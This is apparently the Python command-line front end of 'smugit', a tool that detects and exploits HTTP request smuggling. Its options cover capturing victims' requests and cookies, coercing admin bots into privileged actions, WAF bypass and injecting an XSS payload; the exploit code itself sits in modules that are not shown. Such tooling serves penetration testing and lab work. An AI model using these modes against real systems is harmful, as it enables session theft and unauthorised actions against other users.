"""smugit command-line interface.

    smugit test -t <target> -x <smuggled> [--level N] [...]
    smugit smug -t <target> -x <smuggled> -T CL.TE [-o raw.http] [...]

`test` sweeps the whole matrix and classifies each probe; `smug` fires ONE
technique (-T) and shows the raw response that came back (-o dumps the bytes).
Only -t and -x are required. Defaults: outer request POST (a smuggle needs a
body), smuggled request GET with no extra headers/body.

Flag naming: the outer (-t) request takes --tm/--th/--td; the smuggled (-x)
request takes --xm/--xh/--xd (method / header / data). --th/--xh are repeatable.
"""
from __future__ import annotations

import argparse
import re
import secrets
import sys

from . import __version__

# ASCII banner (mirrors banner.txt). Printed to stderr at startup so stdout /
# --json stay clean; suppress with --no-banner or SMUGIT_NO_BANNER=1.
BANNER = r"""
     _______..___  ___.  __    __    _______  __  .___________.
    /       ||   \/   | |  |  |  |  /  _____||  | |           |
   |   (----`|  \  /  | |  |  |  | |  |  __  |  | `---|  |----`
    \   \    |  |\/|  | |  |  |  | |  | |_ | |  |     |  |
.----)   |   |  |  |  | |  `--'  | |  |__| | |  |     |  |
|_______/    |__|  |__|  \______/   \______| |__|     |__|

--- Author whale120tw (@whale120_tw)
----- https://github.com/whale120tw/SmugIt
--- Detect & Exploit Request Smuggling Easier!
"""


def _print_banner() -> None:
    import os
    if os.environ.get("SMUGIT_NO_BANNER") or "--no-banner" in sys.argv:
        return
    print(BANNER.rstrip("\n"), file=sys.stderr)
    print(f"      smugit {__version__}\n", file=sys.stderr)


# An -x that encodes a privileged *action* (so a confirmed desync that the direct
# smuggle couldn't satisfy is a force-admin lab to coerce, not a direct read).
# This matches the request path/verb shape, not any flag token.
_ACTION_RE = re.compile(r"(\?|reveal|promote|grant|delete|approve|make_?admin|"
                        r"is_?admin|role|enable|activate)", re.I)


def _mutation_hit(q: str):
    """Does `q` (lowercased) name a known obfuscation (H1 te.* or H2 h2*)?
    Returns the matched canonical key, or None."""
    from .mutations import TE_MUTATIONS
    for m in TE_MUTATIONS:
        if q == m.key.lower() or q in m.key.lower() or q in m.label.lower():
            return m.key
    try:
        from .h2smuggle import h2_mutation_keys
        for k in h2_mutation_keys():
            if q == k.lower() or q in k.lower():
                return k
    except Exception:  # noqa: BLE001
        pass
    return None


def _validate_selectors(args) -> str | None:
    """防呆 for -T/--te/--only: catch an obfuscation (小項) passed where a class
    (大項) is expected, and reject an unknown --te/--only. Returns an error
    message, or None if the selectors are fine."""
    from . import smug as _smug
    classes = set(_smug.technique_names()) | {"AUTO", "TE.TE"}

    # -T must be a CLASS, not an obfuscation.
    tech = getattr(args, "technique", None)
    if tech:
        norm = tech.upper()
        if norm not in classes:
            key = _mutation_hit(tech.lower())
            if key is not None:
                sugg = ("H2.TE" if key.startswith("h2te") else
                        "H2.CL" if key.startswith("h2cl") else
                        "H2.CRLF" if key.startswith("h2crlf") else "CL.TE")
                short = key.split(".", 1)[1] if "." in key else key
                return (f"-T {tech!r} is an OBFUSCATION ({key}), not a technique.\n"
                        f"    Obfuscations go in --te; -T takes a class. Try:\n"
                        f"        -T {sugg} --te {short}        (pin the class)\n"
                        f"        -T AUTO --te {short}          (auto-pick the class)\n"
                        f"    Classes (-T): {', '.join(_smug.technique_names())}")
            return (f"unknown -T technique {tech!r}; choose one of: "
                    f"{', '.join(_smug.technique_names())} (or AUTO)")

    # --te must name at least one real obfuscation (no silent fallback to plain).
    te = getattr(args, "te_mutation", None)
    if te and _mutation_hit(te.lower()) is None:
        from .mutations import TE_MUTATIONS
        keys = ", ".join(m.key for m in TE_MUTATIONS[:8])
        return (f"unknown --te obfuscation {te!r} (no key/label matches).\n"
                f"    e.g. {keys}, … (substring ok); --list-techniques for -T.")

    # --only (test) must be classes, not obfuscations.
    only = getattr(args, "only", None)
    if only:
        for tok in (s.strip() for s in only.split(",") if s.strip()):
            if tok.upper() not in classes:
                key = _mutation_hit(tok.lower())
                hint = (f" ({key} is an obfuscation - --only filters CLASSES; "
                        f"obfuscations are swept automatically)" if key else "")
                return (f"--only item {tok!r} is not a class{hint}.\n"
                        f"    Classes: {', '.join(_smug.technique_names())}")
    return None


def _res_satisfied(res, pattern) -> bool:
    """Did the result satisfy the user's --match pattern (or already confirm a
    match)? No token is hardcoded; with no pattern this is False."""
    if (getattr(res.finding, "evidence", None) or {}).get("match"):
        return True
    if not pattern:
        return False
    try:
        rx = re.compile(pattern.encode(), re.I)
    except re.error:
        rx = re.compile(re.escape(pattern.encode()), re.I)
    for ex in getattr(res, "exchanges", []):
        r = getattr(ex, "response", None)
        if r is not None and rx.search(r.raw):
            return True
    return False

from .engine import Options, run_test
from .report import (dump_raw, exit_code, format_line, render_json,
                     render_smug, render_smug_json, render_text)
from .smug import TECHNIQUES, run_smug


def _parse_header(s: str) -> tuple[str, str]:
    name, sep, value = s.partition(":")
    if not sep:
        raise argparse.ArgumentTypeError(f"bad header (want 'Name: Value'): {s!r}")
    return name.strip(), value.strip()


def _parse_body(s: str | None) -> bytes:
    if s is None:
        return b""
    if s.startswith("@"):
        with open(s[1:], "rb") as fh:
            return fh.read()
    return s.encode()


def _common(p: argparse.ArgumentParser) -> None:
    p.add_argument("-t", "--target", required=True,
                   help="outer/front request target (url or host[:port])")
    p.add_argument("-x", "--smuggle", default=None,
                   help="smuggled/back request (path or url). Required for `smug`; "
                        "OPTIONAL for `test` - omit it to probe a random path")
    p.add_argument("--tm", default="POST", help="outer request method (default POST)")
    p.add_argument("--th", action="append", type=_parse_header, default=[],
                   metavar="'Name: Value'", help="outer request header (repeatable)")
    p.add_argument("--td", default=None, help="outer request body (or @file)")
    p.add_argument("--xm", default="GET", help="smuggled request method (default GET)")
    p.add_argument("--xh", action="append", type=_parse_header, default=[],
                   metavar="'Name: Value'", help="smuggled request header (repeatable)")
    p.add_argument("--xd", default=None, help="smuggled request body (or @file)")
    p.add_argument("--level", type=int, choices=(1, 2, 3), default=1,
                   help="1=pollution (differential CL.TE/TE.CL), "
                        "2=+mutation sweep +timing, 3=+CL.CL/CL.0/0.CL/advanced/CVE")
    p.add_argument("--confirm", action="store_true",
                   help="run destructive differential confirmation (poisons the socket)")
    p.add_argument("--only", default=None,
                   help="comma-separated classes to test (e.g. CL.TE,TE.CL,H2.CL)")
    p.add_argument("--timeout", type=float, default=5.0, help="normal socket timeout (s)")
    p.add_argument("--hang-timeout", type=float, default=8.0,
                   help="timeout used to detect a stall (s)")
    p.add_argument("--gap", type=float, default=4.0,
                   help="seconds over baseline that counts as a stall")
    p.add_argument("--retries", type=int, default=2,
                   help="extra attempts to confirm a stall / smuggle (timing + "
                        "differential + sticky); one canary hit across attempts wins")
    p.add_argument("--workers", type=int, default=1,
                   help="concurrent probes (default 1; >1 is UNSAFE for smuggling - "
                        "concurrent probes corrupt each other's connection state "
                        "and cause false negatives)")
    p.add_argument("-k", "--insecure", action="store_true",
                   help="do not verify TLS certificates (this is already the "
                        "default; kept for compatibility)")
    p.add_argument("--verify-tls", dest="verify_tls", action="store_true",
                   help="verify TLS certificates (OFF by default - smuggling "
                        "targets are routinely self-signed)")
    p.add_argument("--no-h2", action="store_true",
                   help="skip HTTP/2 downgrade smuggling probes (test, and smug AUTO)")
    p.add_argument("--no-cve", action="store_true",
                   help="skip CVE attribution + probes (test level 3, and smug AUTO)")
    p.add_argument("--canary", default=None,
                   help="canary token for differential detection (default: random, "
                        "so it cannot collide with a Server banner etc.)")
    p.add_argument("--match", default=None, metavar="REGEX",
                   help="success/loot pattern (regex) to hunt for in smuggled / "
                        "captured / polled responses, e.g. --match 'HTB\\{[0-9a-f]+\\}'. "
                        "Nothing is hardcoded; without it, success is judged "
                        "structurally (response differs / state change)")
    p.add_argument("-v", "--verbose", action="store_true", help="show evidence")
    p.add_argument("--show-safe", action="store_true", help="list safe/negative results too")
    p.add_argument("--json", action="store_true", help="emit JSON instead of text")
    p.add_argument("--record", metavar="DIR",
                   help="write the COMPLETE wire log (every request sent + every "
                        "response received, raw bytes verbatim) into DIR, for "
                        "after-the-fact review of any verdict. Creates "
                        "DIR/transcript.http and DIR/index.jsonl")
    p.add_argument("--no-banner", action="store_true",
                   help="suppress the startup banner (or set SMUGIT_NO_BANNER=1)")


def _opts(a: argparse.Namespace) -> Options:
    only = {s.strip() for s in a.only.split(",")} if a.only else None
    return Options(
        target=a.target, smuggle=a.smuggle,
        outer_method=a.tm, outer_headers=a.th, smuggle_method=a.xm,
        smuggle_headers=a.xh, smuggle_body=_parse_body(a.xd),
        inject_headers=getattr(a, "inject_header", []),
        inject_content=(_parse_body(a.inject_content)
                        if getattr(a, "inject_content", None) is not None else None),
        level=a.level, confirm=a.confirm, timeout=a.timeout,
        hang_timeout=a.hang_timeout, gap=a.gap, retries=a.retries,
        verify=getattr(a, "verify_tls", False) and not a.insecure,
        no_h2=a.no_h2, only=only,
        cve=not a.no_cve, canary=a.canary or ("sg" + secrets.token_hex(4)),
        match=a.match,
        workers=a.workers, technique=getattr(a, "technique", None),
        te_mutation=getattr(a, "te_mutation", None),
        listen=getattr(a, "listen", False),
        listen_time=getattr(a, "listen_time", 60.0),
        capture_length=getattr(a, "capture_length", 0),
        read_back=getattr(a, "read_back", None),
        coerce=getattr(a, "coerce", False),
        poll=getattr(a, "poll", None),
        interval=getattr(a, "interval", 1.0),
        payload_interval=getattr(a, "payload_interval", 10.0),
        cl0_scan=getattr(a, "cl0_scan", False),
        reveal_rewrite=getattr(a, "reveal_rewrite", False),
        reflect_param=getattr(a, "reflect_param", None),
        conn_state=getattr(a, "conn_state", False),
        deep=getattr(a, "deep", False),
        stop_on_success=getattr(a, "stop_on_success", False),
        record=getattr(a, "record", None),
    )


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="smugit",
        description="Automated HTTP Request Smuggling tester (authorized use only).",
    )
    p.add_argument("--version", action="version", version=f"smugit {__version__}")
    sub = p.add_subparsers(dest="cmd", required=True)
    _common(sub.add_parser("test", help="run the full smuggling test matrix"))

    smug = sub.add_parser(
        "smug",
        help="fire ONE technique and show the raw response that came back",
        description="Fire a single chosen smuggling technique and print the raw "
                    "HTTP that came off the wire (smuggling request, carrier "
                    "response, and the poisoned follow-up). Use --output to save "
                    "the exact bytes.",
    )
    _common(smug)
    smug.add_argument("-T", "--technique", default="AUTO",
                      help="attack technique (default AUTO: sweep CL.TE+TE.CL x all "
                           "TE obfuscations, stop on a flag/best delivery); "
                           "or pin one, see --list-techniques")
    smug.add_argument("--te", dest="te_mutation", metavar="KEY",
                      help="pin one TE obfuscation (key or label substring, e.g. "
                           "'xprefix'); default sweeps all until one desyncs")
    smug.add_argument("--inject-header", dest="inject_header", action="append",
                      type=_parse_header, default=[], metavar="'Name: Value'",
                      help="payload header to carry in the smuggled request "
                           "(repeatable), e.g. --inject-header "
                           "'User-Agent: <script>alert(1)</script>' for reflected XSS")
    smug.add_argument("--inject-content", dest="inject_content", default=None,
                      metavar="DATA",
                      help="payload body for the smuggled request (or @file), e.g. "
                           "an XSS/SSTI payload reflected by the smuggled endpoint")
    smug.add_argument("--payload-interval", dest="payload_interval", type=float,
                      default=10.0,
                      help="payload delivery (with --inject-*): seconds between "
                           "re-sends over the --listen-time window (default 10; "
                           "window default 60, set --listen-time 0 for a single shot)")
    smug.add_argument("-o", "--output", metavar="FILE",
                      help="write the raw HTTP conversation (bytes) to FILE, "
                           "or '-' for stdout. In --listen mode this is the "
                           "capture log (default: a random file in /tmp)")
    smug.add_argument("--listen", action="store_true",
                      help="request-capture mode: keep the desync armed for "
                           "--listen-time seconds and stream every captured "
                           "(anomalous) response to the output file")
    smug.add_argument("--listen-time", type=float, default=60.0,
                      help="seconds to listen in --listen mode (default 60)")
    smug.add_argument("--capture-length", type=int, default=0,
                      help="--listen mode: >0 smuggles a request with this "
                           "oversized Content-Length so a victim's request is "
                           "appended (request-capture); 0 = response-queue poison")
    smug.add_argument("--read-back", dest="read_back", metavar="URL",
                      help="--listen request-capture: poll this page to extract "
                           "the stored victim request (cookie)")
    smug.add_argument("--coerce", action="store_true",
                      help="victim-coercion: smuggle -x as a DANGLING privileged "
                           "request so an admin bot completes it, then poll for "
                           "the result (force-admin labs)")
    smug.add_argument("--poll", metavar="PATH",
                      help="--coerce: page to poll for the revealed flag "
                           "(default: the -x path without its query)")
    smug.add_argument("--interval", type=float, default=1.0,
                      help="--coerce: seconds between smuggles (default 1.0)")
    smug.add_argument("--no-auto-coerce", dest="no_auto_coerce", action="store_true",
                      help="do not auto-escalate a flag-less desync on an "
                           "action-like -x to --coerce")
    smug.add_argument("--cl0-scan", dest="cl0_scan", action="store_true",
                      help="scan for CL.0/H2.0 endpoints (static files, redirects, "
                           "non-POST handlers) instead of a single attempt")
    smug.add_argument("--reveal-rewrite", dest="reveal_rewrite", action="store_true",
                      help="reveal front-end-injected headers via a reflecting "
                           "endpoint (-x = reflecting path), auto-tuning length")
    smug.add_argument("--reflect-param", dest="reflect_param", default=None,
                      help="--reveal-rewrite: body param that is reflected "
                           "(it is placed last); default 'q'")
    smug.add_argument("--conn-state", dest="conn_state", action="store_true",
                      help="probe connection-state attacks: first-request routing "
                           "and first-request validation bypass")
    smug.add_argument("--deep", action="store_true",
                      help="sweep chunk-size and line-ending (bare LF/CR) "
                           "mutations in addition to TE obfuscations")
    smug.add_argument("--stop-on-success", dest="stop_on_success",
                      action="store_true",
                      help="stop the sweep at the first --match hit (default: "
                           "test every obfuscation/direction and report them all)")
    smug.add_argument("--list-techniques", action="store_true",
                      help="list available techniques and exit")
    return p


def _vis(b: bytes) -> str:
    """Render bytes with non-printable control characters shown as escapes, so a
    listing is readable and never emits raw control bytes to the terminal."""
    named = {"\t": "\\t", "\r": "\\r", "\n": "\\n",
             "\x0b": "\\v", "\x0c": "\\f", "\x00": "\\0"}
    out = []
    for ch in b.decode("latin1"):
        if ch in named:
            out.append(named[ch])
        elif ord(ch) < 0x20 or ord(ch) == 0x7f:
            out.append(f"\\x{ord(ch):02x}")
        else:
            out.append(ch)
    return "".join(out)


def _print_techniques() -> None:
    print("Available techniques (smugit smug -T NAME):\n")
    print(f"  {'AUTO':<11} [{'differential':<12}] "
          "(default) sweep CL.TE+TE.CL x every TE obfuscation, stop on a flag")
    print(f"  {'TE.TE':<11} [{'differential':<12}] "
          "alias for AUTO: the TE-obfuscation sweep that turns a dual-chunked "
          "setup into CL.TE/TE.CL")
    for t in TECHNIQUES:
        print(f"  {t.name:<11} [{t.kind:<12}] {t.desc}")

    from .mutations import (CHUNK_MUTATIONS, LINE_ENDING_MUTATIONS,  # noqa: PLC0415
                            TE_MUTATIONS)
    print("\nTE obfuscations for CL.TE / TE.CL (smug --te KEY; default sweeps all;"
          " substring ok, e.g. --te tab):\n")
    for m in TE_MUTATIONS:
        raw = _vis(b" | ".join(m.lines))   # escape control bytes for display
        print(f"  {m.key:<22} {m.label:<28} {raw}")

    try:
        from .h2smuggle import h2_mutation_catalog  # noqa: PLC0415
        print("\nHTTP/2 obfuscations for H2.CL / H2.TE / H2.CRLF "
              "(smug -T H2.* --te KEY):\n")
        for key, fam, desc in h2_mutation_catalog():
            print(f"  {key:<22} [{fam:<7}] {desc}")
    except Exception:  # noqa: BLE001
        pass

    deep = ", ".join(m.key for m in LINE_ENDING_MUTATIONS + CHUNK_MUTATIONS)
    print(f"\n  --deep additionally sweeps line-ending / chunk variants "
          f"(not individually pinnable): {deep}")
    print("  A pinned CL.TE/TE.CL still sweeps all TE obfuscations unless you "
          "add --te KEY.")
    print("  Exploit modes (smug ...): --coerce (force an admin bot), "
          "--listen [--capture-length N] [--read-back URL], --conn-state, "
          "--cl0-scan, --reveal-rewrite.")


def main(argv: list[str] | None = None) -> int:
    raw = sys.argv[1:] if argv is None else argv
    _print_banner()
    # --list-techniques short-circuits before -t/-x are required.
    if "smug" in raw and "--list-techniques" in raw:
        _print_techniques()
        return 0

    args = build_parser().parse_args(argv)
    err = _validate_selectors(args)
    if err is not None:
        print(f"smugit: error: {err}", file=sys.stderr)
        return 2
    # -x is required for `smug` (it fires one specific smuggled request), but
    # OPTIONAL for `test`: with no -x, test smoke-probes a RANDOM path - its
    # distinctive (likely-404) response is exactly what the positional oracle
    # looks for in the victim slot, so a random path is a fine default probe.
    if getattr(args, "smuggle", None) is None:
        if args.cmd == "smug":
            print("smugit: error: the following argument is required for `smug`: "
                  "-x/--smuggle (the request to smuggle)", file=sys.stderr)
            return 2
        args.smuggle = "/smugit-" + secrets.token_hex(4)
        print(f"[*] no -x given; test mode is probing a random path: "
              f"{args.smuggle}", file=sys.stderr)
    opts = _opts(args)

    # --record: install the complete-wire recorder BEFORE anything sends a packet
    # (fingerprint/baseline/sticky all do), and make sure it is flushed + its path
    # announced even if a branch returns early or the user hits Ctrl-C.
    if getattr(args, "record", None):
        import atexit
        from . import core as _core
        from .record import Recorder
        _rec = Recorder(opts.record, target=opts.target, cmd=args.cmd)
        _core.set_recorder(_rec)
        print(f"[*] recording the complete wire log to {_rec.transcript_path} "
              f"(+ index.jsonl)", file=sys.stderr)

        def _finish_record() -> None:
            _rec.close()
            _core.set_recorder(None)
            print(f"[+] wire log written to {_rec.transcript_path}", file=sys.stderr)
        atexit.register(_finish_record)

    def progress(name: str) -> None:
        if args.verbose:
            print(f"  .. {name}", file=sys.stderr)

    live_color = sys.stderr.isatty()

    def on_finding(f) -> None:
        # Live results to stderr (never stdout, so --json stays clean):
        # verbose -> every test; otherwise -> only confirmed VULN as it's found.
        if args.verbose or f.severity == "vuln":
            print(format_line(f, live_color), file=sys.stderr)
            # In verbose, surface the reason live (esp. errors) - not just in the
            # final report. Stay terse for SAFE.
            if args.verbose and f.detail and f.severity != "safe":
                print(f"        {f.detail}", file=sys.stderr)

    if args.cmd == "smug" and getattr(args, "coerce", False):
        from . import exploit
        log = _LiveLog(getattr(args, "output", None), opts.target, "coerce")

        def _coerce_ev(sent, r, flag):
            print(f"  .. [{sent}] polled {getattr(r, 'status', '?')} "
                  + (f"HIT={flag}" if flag else ""), file=sys.stderr)
            log.event(f"poll #{sent}  status={getattr(r, 'status', '?')}"
                      + (f"  HIT={flag}" if flag else ""), r)

        res = None
        try:
            res = exploit.run_coerce(opts, progress=progress, on_event=_coerce_ev)
        finally:
            log.close(res)   # flush + print path even on Ctrl-C
        render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    if args.cmd == "smug" and getattr(args, "cl0_scan", False):
        from . import exploit
        res = exploit.run_cl0_scan(opts, progress=progress)
        render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    if args.cmd == "smug" and getattr(args, "reveal_rewrite", False):
        from . import exploit
        res = exploit.run_reveal_rewrite(opts, progress=progress)
        render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    if args.cmd == "smug" and getattr(args, "conn_state", False):
        from . import exploit
        res = exploit.run_connstate(opts, progress=progress)
        render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    if args.cmd == "smug" and (getattr(args, "inject_header", None)
                               or getattr(args, "inject_content", None)):
        from . import exploit
        log = _LiveLog(getattr(args, "output", None), opts.target, "inject")

        def _inject_ev(sent, r, hit):
            print(f"  .. inject [{sent}] polled {getattr(r, 'status', '?')}"
                  + (f"  MATCH={hit}" if hit else ""), file=sys.stderr)
            log.event(f"poll #{sent}  status={getattr(r, 'status', '?')}"
                      + (f"  MATCH={hit}" if hit else ""), r)

        res = None
        try:
            res = exploit.run_inject(opts, progress=progress, on_event=_inject_ev)
        finally:
            log.close(res)
        render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    if args.cmd == "smug" and args.listen:
        return _run_listen(args, opts, live_color)

    if args.cmd == "smug":
        out = getattr(args, "output", None)
        # One log for the whole run (-o, else an auto /tmp file announced up front).
        # We persist the smug attempt's result the moment it returns, so a suspected
        # WAF-bypass smuggled response is on disk BEFORE any auto-coerce step.
        log = _LiveLog(out, opts.target, "smug")
        res = None
        try:
            res = run_smug(opts, progress=progress, on_finding=on_finding)
            log.result(res)   # persist the smug attempt NOW (never washed away)
            # Auto-escalate: a confirmed desync on an action-like -x that the direct
            # (unauthenticated) smuggle did not satisfy is usually a force-admin lab.
            if (not getattr(args, "no_auto_coerce", False)
                    and res.kind == "differential"
                    and res.finding.severity == "vuln"
                    and not _res_satisfied(res, opts.match)
                    and _ACTION_RE.search(opts.smuggle or "")):
                print("[*] desync confirmed but the direct (unauthenticated) smuggle "
                      "did not satisfy the goal - this is a force-admin action; "
                      "escalating to --coerce (forcing a victim). Ctrl-C to skip.",
                      file=sys.stderr)
                from . import exploit

                def _auto_coerce_ev(sent, r, hit):
                    print(f"  .. coerce [{sent}] polled {getattr(r, 'status', '?')}"
                          + (f"  HIT={hit}" if hit else ""), file=sys.stderr)
                    log.event(f"coerce poll #{sent} status={getattr(r,'status','?')}"
                              + (f"  HIT={hit}" if hit else ""), r)

                cres = exploit.run_coerce(opts, progress=progress,
                                          on_event=_auto_coerce_ev)
                # MERGE, never replace: keep the smug smuggled-response exchanges
                # (the suspected WAF-bypass content) and both findings.
                smug_f = res.finding
                res.exchanges = list(res.exchanges) + list(cres.exchanges)
                if cres.finding.severity == "vuln":
                    res.finding = cres.finding
                    res.extra = [smug_f] + list(res.extra) + list(cres.extra)
                    res.technique = f"{res.technique} -> coerce"
                    res.kind = "coerce"
                else:
                    res.finding.detail += ("  [auto-coerce saw no state change; pass "
                                           "--match for the success token, a longer "
                                           "--listen-time, or set --poll]")
                    res.extra = list(res.extra) + [cres.finding] + list(cres.extra)
        finally:
            log.close(res)
        if out == "-":
            sys.stdout.buffer.write(dump_raw(res))
        elif args.json:
            render_smug_json(res)
        else:
            render_smug(res, color=sys.stdout.isatty(), verbose=args.verbose)
        return exit_code(res)

    res = run_test(opts, progress=progress, on_finding=on_finding)
    if args.json:
        render_json(res)
    else:
        render_text(res, color=sys.stdout.isatty(), verbose=args.verbose,
                    show_safe=args.show_safe)
    return exit_code(res)


def _write_raw(path: str, res) -> None:
    with open(path, "wb") as fh:
        fh.write(dump_raw(res))
    print(f"[+] raw conversation written to {path}", file=sys.stderr)


def _tmp_dir() -> str:
    import os
    import tempfile
    return "/tmp" if os.path.isdir("/tmp") and os.access("/tmp", os.W_OK) \
        else tempfile.gettempdir()


class _LiveLog:
    """A streaming output file for the ongoing modes (coerce / inject). Writes and
    FLUSHES each event as it happens, so `tail -f` works and a Ctrl-C mid-run still
    leaves every event captured so far on disk. If no -o is given it opens a random
    file in /tmp and prints the path at the end; with -o it streams there instead.
    (-o - / stdout streaming is left to the normal renderer.)"""

    def __init__(self, out: str | None, target: str, mode: str):
        import os
        import tempfile
        import time as _t
        self.enabled = out != "-"           # '-' => stdout, handled elsewhere
        self.explicit = bool(out) and out != "-"
        self.fh = None
        self.path = None
        if not self.enabled:
            return
        if not self.explicit:
            fd, out = tempfile.mkstemp(prefix=f"smugit-{mode}-", suffix=".txt",
                                       dir=_tmp_dir())
            os.close(fd)
        self.path = out
        self.fh = open(out, "wb")
        self.fh.write((f"# smugit {mode}\n# target: {target}\n"
                       f"# started: {_t.strftime('%Y-%m-%d %H:%M:%S')}\n"
                       f"# (streamed live; safe to tail -f)\n\n").encode())
        self.fh.flush()
        if self.explicit:
            print(f"[*] streaming live {mode} log to {self.path} (tail -f to watch)",
                  file=sys.stderr)
        else:
            print(f"[*] created temp log file: {self.path} (no -o given; tail -f "
                  f"to watch)", file=sys.stderr)

    def event(self, label: str, resp=None) -> None:
        if self.fh is None:
            return
        self.fh.write(f"\n===== {label} =====\n".encode("latin1", "replace"))
        raw = getattr(resp, "raw", None)
        if raw:
            self.fh.write(raw if raw.endswith(b"\n") else raw + b"\n")
        self.fh.flush()

    def result(self, res) -> None:
        """Persist a SmugResult's findings + raw exchanges RIGHT NOW (flushed), so
        the suspected content (e.g. a WAF-bypassed smuggled response) is on disk
        before any later step - a following coerce can never wash it away."""
        if self.fh is None or res is None:
            return
        for fnd in res.findings:
            self.fh.write(f"\n# [{fnd.severity.upper()}] {fnd.cls} - "
                          f"{fnd.detail}\n".encode("latin1", "replace"))
        for ex in res.exchanges:
            self.event(ex.label, ex.response)
        self.fh.flush()

    def close(self, res=None) -> None:
        if self.fh is None:
            return
        try:
            if res is not None:
                self.fh.write(b"\n===== final raw conversation =====\n")
                self.fh.write(dump_raw(res))
            self.fh.flush()
        finally:
            self.fh.close()
        print(f"[+] logged into: {self.path}", file=sys.stderr)


def _run_listen(args, opts: Options, color: bool) -> int:
    """smug --listen: stream every capture to the output file for the whole
    window (default: a random /tmp file)."""
    import os
    import tempfile
    from .report import (capture_header_bytes, capture_live_line,
                         capture_record_bytes, render_capture)

    out = getattr(args, "output", None)
    if not out or out == "-":
        fd, out = tempfile.mkstemp(prefix="smugit-capture-", suffix=".txt", dir="/tmp")
        os.close(fd)
    fh = open(out, "wb")
    fh.write(capture_header_bytes(opts.target, (opts.technique or "CL.TE").upper(),
                                  "request-capture" if opts.capture_length > 0
                                  else "response-queue", opts.listen_time))
    fh.flush()

    print(f"[*] listening {opts.listen_time:.0f}s on {opts.target} "
          f"({(opts.technique or 'CL.TE').upper()}); log -> {out}", file=sys.stderr)

    def progress(name: str) -> None:
        print(f"  .. {name}", file=sys.stderr)

    def on_capture(ex, baseline) -> None:
        fh.write(capture_record_bytes(ex))
        fh.flush()
        print(capture_live_line(ex, color), file=sys.stderr)

    try:
        res = run_smug(opts, progress=progress, on_capture=on_capture)
    finally:
        fh.flush()
        fh.close()

    render_capture(res, out, color=sys.stdout.isatty())
    return exit_code(res)


if __name__ == "__main__":
    sys.exit(main())
